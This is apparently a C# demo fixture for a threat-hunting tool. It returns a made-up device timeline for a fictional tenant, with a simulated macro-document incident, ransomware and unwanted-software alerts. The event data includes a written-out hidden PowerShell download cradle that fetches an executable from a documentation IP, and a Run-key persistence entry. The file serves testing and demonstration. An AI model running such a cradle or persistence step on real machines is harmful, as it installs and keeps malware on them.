using System.Globalization;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;

namespace LibreDevOps.Ldo.Demo.Hunting;

/// <summary>
/// The made-up tenant's answer to a device timeline query: what its devices did lately. On
/// lt-con-0142, a macro document fetched over the web starts the download cradle behind incident
/// 4127; lt-con-0087 was rebuilt, so one old event comes from its earlier device id. The answer
/// keeps to the devices, kinds, start and limit the query names. Every address is from the ranges
/// kept for documentation and every domain is an example one.
/// </summary>
internal static partial class DemoTimeline
{
    private const string Laptop = "lt-con-0142.contoso.example";
    private const string LaptopId = "186cfe7215d5730b6263b32d5b63215c8dcc0f39";
    private const string Older = "lt-con-0087.contoso.example";
    private const string OlderId = "5f22eae02c33096ad93ed2aa568b176ff81f83c4";
    private const string Rebuilt = "0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e";
    private const string Kiosk = "ws-con-0019.contoso.example";
    private const string KioskId = "b37cd180817ddcd0d4f85cd9f2ad114678958e17";
    private const string Downloads = @"C:\Users\morgan.lee\Downloads\";

    private static readonly string[] Columns = ["Timestamp", "Type", "ActionType", "Detail", "Account", "Process", "DeviceName", "DeviceId", "Id"];

    /// <summary>Whether a query is the device timeline query.</summary>
    /// <param name="query">The query.</param>
    /// <returns>Whether it is.</returns>
    public static bool Asks(string query) =>
        query.StartsWith("let device = dynamic(", StringComparison.Ordinal) && query.Contains("| top ", StringComparison.Ordinal);

    /// <summary>The answer as Graph would send it.</summary>
    /// <param name="query">The query.</param>
    /// <param name="now">When it is asked.</param>
    /// <returns>The answer's body.</returns>
    public static JsonObject Answer(string query, DateTimeOffset now)
    {
        string[] names = [.. NamesPattern().Match(query).Groups[1].Value.Split(',').Select(name => name.Trim().Trim('"'))];
        HashSet<string> kinds = [.. KindPattern().Matches(query).Select(match => match.Groups[1].Value.Replace('_', '-'))];
        DateTimeOffset since = DateTimeOffset.Parse(SincePattern().Match(query).Groups[1].Value, CultureInfo.InvariantCulture);
        int limit = int.Parse(LimitPattern().Match(query).Groups[1].Value, CultureInfo.InvariantCulture);

        JsonArray schema = [];
        foreach (string column in Columns)
        {
            schema.Add(new JsonObject { ["name"] = column, ["type"] = column == "Timestamp" ? "DateTime" : "String" });
        }

        JsonArray results = [];
        foreach (Row row in Rows(now)
            .Where(row => kinds.Contains(row.Kind) && row.Time >= since && Named(row.Device, names))
            .OrderByDescending(row => row.Time)
            .Take(limit))
        {
            results.Add(new JsonObject
            {
                ["Timestamp"] = row.Time.UtcDateTime.ToString("yyyy-MM-dd'T'HH:mm:ss.fffffff'Z'", CultureInfo.InvariantCulture),
                ["Type"] = row.Kind,
                ["ActionType"] = row.Action,
                ["Detail"] = row.Detail,
                ["Account"] = row.Account,
                ["Process"] = row.Process,
                ["DeviceName"] = row.Device,
                ["DeviceId"] = row.DeviceId,
                ["Id"] = row.Id,
            });
        }

        return new JsonObject { ["schema"] = schema, ["results"] = results };
    }

    // As the query's filter: the FQDN, the host name, or a host name's first label.
    private static bool Named(string device, string[] names) =>
        names.Any(name => string.Equals(device, name, StringComparison.OrdinalIgnoreCase)
            || device.StartsWith(name + ".", StringComparison.OrdinalIgnoreCase));

    private static IEnumerable<Row> Rows(DateTimeOffset now)
    {
        DateTimeOffset At(double minutes) => now.AddMinutes(-minutes);
        Row OnLaptop(double minutes, string kind, string action, string detail, string account, string process, string id) =>
            new(At(minutes), kind, action, detail, account, process, Laptop, LaptopId, id);

        // lt-con-0142: a macro document, the cradle it starts, and what that fetched.
        yield return OnLaptop(34, "other", "AntivirusDetection", @"C:\Users\morgan.lee\AppData\Roaming\upd.exe", "morgan.lee", "invoice-2291.exe", "10531");
        yield return OnLaptop(35, "registry", "RegistryValueSet", @"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run Updater = C:\Users\morgan.lee\AppData\Roaming\upd.exe", "morgan.lee", "invoice-2291.exe", "10529");
        yield return OnLaptop(36, "alert", "Medium", "A file downloaded from the internet was run from a Downloads folder", string.Empty, string.Empty, "da4127-2");
        yield return OnLaptop(36.5, "process", "ProcessCreated", Downloads + "invoice-2291.exe", "morgan.lee", "explorer.exe", "10524");
        yield return OnLaptop(37, "file", "FileCreated", Downloads + "invoice-2291.exe", "morgan.lee", "powershell.exe", "10522");
        yield return OnLaptop(37.5, "network", "ConnectionSuccess", "203.0.113.66:80 http://203.0.113.66/a", "morgan.lee", "powershell.exe", "10519");
        yield return OnLaptop(38, "alert", "High", "Suspicious PowerShell download cradle", string.Empty, string.Empty, "da4127-1");
        yield return OnLaptop(38.1, "image-load", "ImageLoaded", @"C:\Windows\System32\amsi.dll", "morgan.lee", "powershell.exe", "10515");
        yield return OnLaptop(38.2, "process", "ProcessCreated", "powershell.exe -NoProfile -WindowStyle Hidden -Command \"iwr http://203.0.113.66/a -OutFile " + Downloads + "invoice-2291.exe\"", "morgan.lee", "WINWORD.EXE", "10512");
        yield return OnLaptop(38.5, "process", "ProcessCreated", "\"WINWORD.EXE\" /n \"" + Downloads + "Remittance.docm\"", "morgan.lee", "explorer.exe", "10508");
        yield return OnLaptop(40, "file", "FileCreated", Downloads + "Remittance.docm", "morgan.lee", "msedge.exe", "10503");
        yield return OnLaptop(41, "network", "ConnectionSuccess", "198.51.100.23:443 https://files.example.net/remit", "morgan.lee", "msedge.exe", "10501");
        yield return OnLaptop(180, "logon", "LogonSuccess", "Interactive", "morgan.lee", "winlogon.exe", "10422");
        yield return OnLaptop(300, "network", "ConnectionSuccess", "192.0.2.10:443 https://update.contoso.example", "system", "svchost.exe", "10388");
        yield return OnLaptop(1560, "process", "ProcessCreated", @"C:\Windows\System32\gpupdate.exe /target:computer", "system", "svchost.exe", "10107");
        yield return OnLaptop(4320, "logon", "LogonSuccess", "RemoteInteractive from 192.0.2.44", "it.support", "winlogon.exe", "9711");

        // lt-con-0087: rebuilt, so an old event comes from the device id it had before.
        yield return new Row(At(22), "logon", "LogonSuccess", "Interactive", "jordan.blake", "winlogon.exe", Older, OlderId, "7740");
        yield return new Row(At(4340), "alert", "High", "Ransomware behaviour was detected in the file system", string.Empty, string.Empty, Older, OlderId, "da4109-1");
        yield return new Row(At(17280), "process", "ProcessCreated", @"C:\Windows\System32\sysprep\sysprep.exe /generalize /oobe", "system", "cmd.exe", Older, Rebuilt, "512");

        // ws-con-0019: a kiosk, and the unwanted software found on it.
        yield return new Row(At(41), "logon", "LogonSuccess", "Interactive", "kiosk", "winlogon.exe", Kiosk, KioskId, "3321");
        yield return new Row(At(1200), "alert", "Low", "'Presenoker' unwanted software was detected", string.Empty, string.Empty, Kiosk, KioskId, "da4118-1");
        yield return new Row(At(1201), "file", "FileCreated", @"C:\Users\kiosk\AppData\Local\Temp\toolbar-setup.exe", "kiosk", "msedge.exe", Kiosk, KioskId, "3207");
    }

    [GeneratedRegex(@"\Alet device = dynamic\(\[([^\]]*)\]\);")]
    private static partial Regex NamesPattern();

    [GeneratedRegex(@"^let ([a-z_]+)_events = ", RegexOptions.Multiline)]
    private static partial Regex KindPattern();

    [GeneratedRegex(@"Timestamp >= datetime\(([^)]+)\)")]
    private static partial Regex SincePattern();

    [GeneratedRegex(@"\| top ([0-9]+) by Timestamp desc")]
    private static partial Regex LimitPattern();

    private sealed record Row(DateTimeOffset Time, string Kind, string Action, string Detail, string Account, string Process, string Device, string DeviceId, string Id);
}
